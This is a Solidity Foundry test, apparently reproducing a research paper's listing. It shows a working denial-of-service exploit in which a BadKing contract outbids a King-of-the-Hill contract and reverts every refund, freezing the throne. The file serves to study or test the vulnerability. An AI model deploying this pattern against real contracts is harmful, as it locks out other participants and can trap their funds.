// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "forge-std/Test.sol";

interface IKoTH {
    function prize() external view returns (uint);
    function claimThrone() external payable;
}

/// Paper Listing 3: a king that rejects every refund.
/// Changes from the listing: the report declares IKoTH (it cannot import the
/// receiver's KoTH, which lives in the condition file that imports this one),
/// calls play() on the instance rather than the type, and computes the bid
/// before vm.prank so the prank applies to the bid itself.
contract BadKing {
    receive() external payable {
        revert("no refund");
    }

    function play(address koth) external payable {
        IKoTH(koth).claimThrone{value: msg.value}();
    }
}

contract BugReport is Test {
    function attack(address addr) internal {
        BadKing attacker = new BadKing();
        uint bid = IKoTH(addr).prize() + 1 wei;
        vm.deal(address(attacker), bid);
        vm.prank(address(attacker)); // adopt role
        attacker.play{value: bid}(addr);
    }
}
